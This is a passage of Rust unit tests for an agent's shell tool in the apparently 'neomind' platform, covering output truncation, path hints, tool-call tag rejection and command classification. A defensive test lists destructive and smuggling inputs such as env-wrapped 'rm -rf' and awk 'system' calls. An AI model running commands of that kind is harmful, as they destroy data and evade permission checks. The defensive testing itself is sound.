        let tool = ShellTool::new(ShellConfig {
            enabled: true,
            timeout_secs: 10,
            max_output_chars: 10_000,
        });

        // 1) Single-quoted JSON payload preserves keys, trailing fields, and closing quote.
        let long_cjk = "步骤说明：固定起床进食作息，保持情绪平稳。".repeat(80);
        let sq_cmd = format!(
            "true '{{\"text\":\"{long_cjk}\",\"color\":\"black\",\"bg\":\"white\",\"scale\":3}}'"
        );
        let sq_res = tool
            .execute(serde_json::json!({ "command": sq_cmd }))
            .await
            .expect("single-quoted JSON executes");
        let sq_echo = sq_res.data["command"].as_str().expect("command string");
        assert!(sq_echo.contains("\"text\":\""));
        assert!(sq_echo.contains("\"color\":\"black\""));
        assert!(sq_echo.contains("\"bg\":\"white\""));
        assert!(sq_echo.contains("\"scale\":3"));
        assert!(sq_echo.ends_with("}'"));
        assert!(sq_echo.chars().count() < 512, "got: {sq_echo}");

        // 2) Double-quoted shell JSON with `\"` escapes preserves escaped trailing fields.
        let dq_cmd = format!(r#"true "{{\"text\":\"{long_cjk}\",\"color\":\"black\"}}""#);
        let dq_res = tool
            .execute(serde_json::json!({ "command": dq_cmd }))
            .await
            .expect("double-quoted JSON executes");
        let dq_echo = dq_res.data["command"].as_str().expect("command string");
        assert!(dq_echo.contains(r#"\"text\":\""#));
        assert!(dq_echo.contains(r#"\"color\":\"black\"}"#));
        assert!(dq_echo.chars().count() < 512, "got: {dq_echo}");

        // 3) Non-JSON huge command preserves BOTH head and tail markers.
        let payload: String = "测试文字".repeat(250);
        let cmd = format!("true '{payload} END_MARKER'");
        let res = tool
            .execute(serde_json::json!({ "command": cmd }))
            .await
            .expect("long command executes");
        assert_eq!(res.data["exit_code"], 0);
        let echoed = res.data["command"].as_str().expect("command string");
        assert!(echoed.starts_with("true '"), "must keep head: {echoed}");
        assert!(
            echoed.ends_with("END_MARKER'"),
            "must keep tail marker: {echoed}"
        );
        assert!(echoed.contains("omitted"), "must mark omission: {echoed}");
        assert!(
            echoed.chars().count() < 600,
            "bounded command echo exceeded 600 chars: {}",
            echoed.chars().count()
        );

        // 4) Short command stays verbatim.
        let short_res = tool
            .execute(serde_json::json!({ "command": "echo short_cmd" }))
            .await
            .expect("short command executes");
        assert_eq!(short_res.data["command"], "echo short_cmd");
    }

    #[test]
    fn subprocess_split_path_hint_catches_flagged_ls_and_devnull_find() {
        let cmd = "ls -la /content/sandboxes/w2/neomind Application Support cexo7nee; echo '---'";
        let stderr = "ls: cannot access '/content/sandboxes/w2/neomind': No such file or directory\nls: cannot access 'Application': No such file or directory";
        let hint = subprocess::subprocess_split_path_hint(cmd, stderr)
            .expect("ls -la with unquoted spaced path must surface split-path hint");
        assert!(hint.contains("double quotes"), "got: {hint}");

        let tmp = tempfile::tempdir().unwrap();
        let spaced = tmp.path().join("neomind Application Support xyz");
        std::fs::create_dir_all(&spaced).unwrap();
        let find_cmd = format!(
            "find {} -maxdepth 3 -iname \"ops_policy*\" 2>/dev/null",
            spaced.display()
        );
        let find_hint = subprocess::subprocess_split_path_hint(&find_cmd, "")
            .expect("2>/dev/null find with existing unquoted spaced dir must surface hint");
        assert!(find_hint.contains("double quotes"), "got: {find_hint}");
    }

    #[test]
    fn redb_binary_read_hint_redirects_text_tools_only() {
        let h1 = subprocess::subprocess_redb_binary_read_hint("cat data/devices.redb")
            .expect("cat .redb should trigger hint");
        assert!(h1.contains("neomind device list"), "got: {h1}");

        let h2 = subprocess::subprocess_redb_binary_read_hint("grep coldroom dashboards.redb")
            .expect("grep .redb should trigger hint");
        assert!(h2.contains("internal binary databases"), "got: {h2}");

        assert!(
            subprocess::subprocess_redb_binary_read_hint("ls -la data/devices.redb").is_none(),
            "ls metadata check on .redb should not trigger text-read hint"
        );
    }

    #[test]
    fn dangerous_host_subcommands_never_classify_as_read_query() {
        for cmd in [
            "env rm -rf /tmp/x",
            "env FOO=1 neomind device delete d1",
            "env -S'rm -rf /tmp/x'",
            "env -iS'rm -rf /tmp/x'",
            "env -vS'rm -rf /tmp/x'",
            "env -iu ls neomind device delete d1",
            "env -P ls /bin/rm -rf /tmp/x",
            "awk 'BEGIN { system(\"id\") }'",
            "arp -d 1.2.3.4",
            "arp -da",
            "arp -S 1.2.3.4 00:11:22:33:44:55",
            "hostname evil",
            "hostname --file=/etc/hostname",
            "hostname -b",
        ] {
            let cap = classify_shell_capability(cmd);
            assert!(
                !cap.read_only,
                "command `{cmd}` must NOT be classified as read-only"
            );
        }
        assert!(classify_shell_capability("hostname").read_only);
        assert!(classify_shell_capability("env").read_only);
        assert!(classify_shell_capability("env -iu FOO ls").read_only);
    }

    #[tokio::test]
    async fn shell_rejects_leaked_tool_call_xml_tags_without_spawning() {
        let tool = ShellTool::new(ShellConfig {
            enabled: true,
            timeout_secs: 10,
            max_output_chars: 10000,
        });
        for bad in [
            "neomind dashboard add-components dash-1 --params</arg_key><arg_value>{\"components\":[]}",
            "<tool_call>{\"name\":\"shell\",\"arguments\":{\"command\":\"ls\"}}</tool_call>",
            "echo hi</arg_value>",
        ] {
            let err = tool
                .execute(serde_json::json!({ "command": bad }))
                .await
                .unwrap_err();
            match err {
                ToolError::InvalidArguments(msg) => {
                    assert!(
                        msg.contains("XML") || msg.contains("tool-call"),
                        "unexpected message: {msg}"
                    );
                }
                other => panic!("expected InvalidArguments for `{bad}`, got {other:?}"),
            }
        }

        // Legitimate shell redirections, heredocs, and HTML text remain allowed.
        let ok_echo = tool
            .execute(serde_json::json!({ "command": "echo '<html><body>ok</body></html>'" }))
            .await
            .expect("ordinary HTML echo must still run");
        assert_eq!(ok_echo.data["exit_code"], 0);
    }

    #[test]
    fn wrapped_neomind_hint_ignores_sandbox_directory_paths_in_python() {
        assert!(!super::exec::is_wrapped_or_piped_neomind(
            r#"python3 -c "p='/content/sandboxes/w2/neomind Application Support/ops_policy.yaml'; print(open(p).read())""#
        ));
        assert!(super::exec::is_wrapped_or_piped_neomind(
            r#"python3 -c "import subprocess; subprocess.run(['neomind', 'device', 'list'])""#
        ));
        assert!(super::exec::is_wrapped_or_piped_neomind(
            r#"sh -c "neomind device list""#
        ));
    }

    #[test]
    fn in_process_output_format_honors_explicit_text_and_defaults_to_json() {
        use neomind_cli_ops::types::OutputFormat;
        assert_eq!(
            super::dispatch::in_process_output_format(&[
                "neomind".into(),
                "device".into(),
                "list".into()
            ]),
            OutputFormat::Json
        );
        assert_eq!(
            super::dispatch::in_process_output_format(&[
                "neomind".into(),
                "device".into(),
                "get".into(),
                "coldroom-02".into(),
                "--format".into(),
                "text".into(),
            ]),
            OutputFormat::Human
        );
        assert_eq!(
            super::dispatch::in_process_output_format(&[
                "neomind".into(),
                "device".into(),
                "list".into(),
                "--format=human".into(),
            ]),
            OutputFormat::Human
        );
    }

    #[tokio::test]
    async fn neomind_binary_probe_returns_in_process_hint_and_domain_index() {
        assert!(super::exec::is_neomind_binary_probe("which neomind"));
        assert!(super::exec::is_neomind_binary_probe("command -v neomind"));
        assert!(super::exec::is_neomind_binary_probe("type neomind"));
        assert!(super::exec::is_neomind_binary_probe("whereis neomind"));
        assert!(super::exec::is_neomind_binary_probe(
            "echo \"=== check ===\" && which neomind"
        ));
        assert!(!super::exec::is_neomind_binary_probe("which python3"));
        assert!(!super::exec::is_neomind_binary_probe("ls -la"));
        assert!(!super::exec::is_neomind_binary_probe("neomind device list"));

        let tool = ShellTool::new(ShellConfig {
            enabled: true,
            timeout_secs: 5,
            max_output_chars: 10_000,
        });
        let first = tool
            .execute_command_with_timeout_origin(
                "which neomind",
                None,
                std::time::Duration::from_secs(5),
                false,
            )
            .await
            .expect("probe should succeed");
        assert_eq!(first.exit_code, Some(0));
        assert!(first.stdout.contains("in-process built-in CLI"));
        assert!(
            first
                .domain_index
                .as_deref()
                .is_some_and(|d| d.contains("neomind CLI domain index"))
        );

        let second = tool
            .execute_command_with_timeout_origin(
                "command -v neomind",
                None,
                std::time::Duration::from_secs(5),
                false,
            )
            .await
            .expect("second probe should succeed");
        assert_eq!(second.exit_code, Some(0));
        assert!(second.domain_index.is_none());
    }

    #[test]
    #[serial_test::serial]
    fn resolve_api_base_uses_bound_listen_port_when_env_unset() {
        struct RestoreGuard {
            prev_env: Option<String>,
            prev_port: u16,
        }
        impl Drop for RestoreGuard {
            fn drop(&mut self) {
                neomind_core::advertise::set_http_listen_port(self.prev_port);
                unsafe {
                    match self.prev_env.take() {
                        Some(v) => std::env::set_var("NEOMIND_API_BASE", v),
                        None => std::env::remove_var("NEOMIND_API_BASE"),
                    }
                }
            }
        }
        let _restore = RestoreGuard {
            prev_env: std::env::var("NEOMIND_API_BASE").ok(),
            prev_port: neomind_core::advertise::http_listen_port(),
        };
        unsafe {
            std::env::remove_var("NEOMIND_API_BASE");
        }
        neomind_core::advertise::set_http_listen_port(19455);
        assert_eq!(
            ShellTool::resolve_api_base().as_deref(),
            Some("http://127.0.0.1:19455/api")
        );
        unsafe {
            std::env::set_var("NEOMIND_API_BASE", "http://127.0.0.1:28888/api");
        }
        assert_eq!(
            ShellTool::resolve_api_base().as_deref(),
            Some("http://127.0.0.1:28888/api")
        );
    }

    #[test]
    fn recovery_hint_redirects_operation_delete_and_device_control_delete() {
        let op_hint = ShellTool::recovery_hint(
            "neomind operation delete --help",
            "",
            "error: unrecognized subcommand 'delete'",
        )
        .expect("operation delete hint");
        assert!(
            op_hint.contains("neomind <device|rule|agent|dashboard|transform|message> delete <ID>")
        );

        let ctrl_hint = ShellTool::recovery_hint(
            "neomind device control temp-clean-del-en delete --param device_id=temp-clean-del-en",
            "",
            "API error (400): command 'delete' not found",
        )
        .expect("device control delete hint");
        assert!(ctrl_hint.contains("neomind device delete <ID>"));
    }
}
